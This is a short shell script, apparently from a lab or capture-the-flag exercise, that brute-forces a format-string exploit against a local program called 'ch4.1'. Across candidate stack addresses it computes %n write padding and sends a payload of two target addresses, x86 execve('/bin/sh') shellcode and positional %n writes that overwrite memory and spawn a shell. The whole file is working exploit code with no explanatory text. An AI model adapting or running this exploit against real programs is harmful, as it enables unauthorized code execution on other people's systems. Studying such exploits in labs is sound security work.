#!/bin/sh
for ((i = 0; i < 400; i += 4)); do
    target=$((0xffffc88c + i))

    low=$((target & 0xffff))
    high=$(((target >> 16) & 0xffff))

    # Six existing bytes, eight address bytes, and 32 shellcode bytes.
    count=$((6 + 8 + 32))

    low_padding=$(((low - count) & 0xffff))
    count=$((count + low_padding))

    high_padding=$(((high - count) & 0xffff))

    printf 'offset=%d target=%#x low_padding=%d high_padding=%d\n' \
        "$i" "$target" "$low_padding" "$high_padding"

    ./ch4.1 localhost $'\x6c\x21\x07\x08\x6e\x21\x07\x08\xeb\x11\x5b\x31\xc0\x88\x43\x07\x5f\x50\x53\x31\xd2\x89\xe1\xb0\x0b\xcd\x80\xe8\xea\xff\xff\xff\x2f\x62\x69\x6e\x2f\x73\x68\x41'"%${low_padding}x%266\$n%${high_padding}x%267\$n" 0
done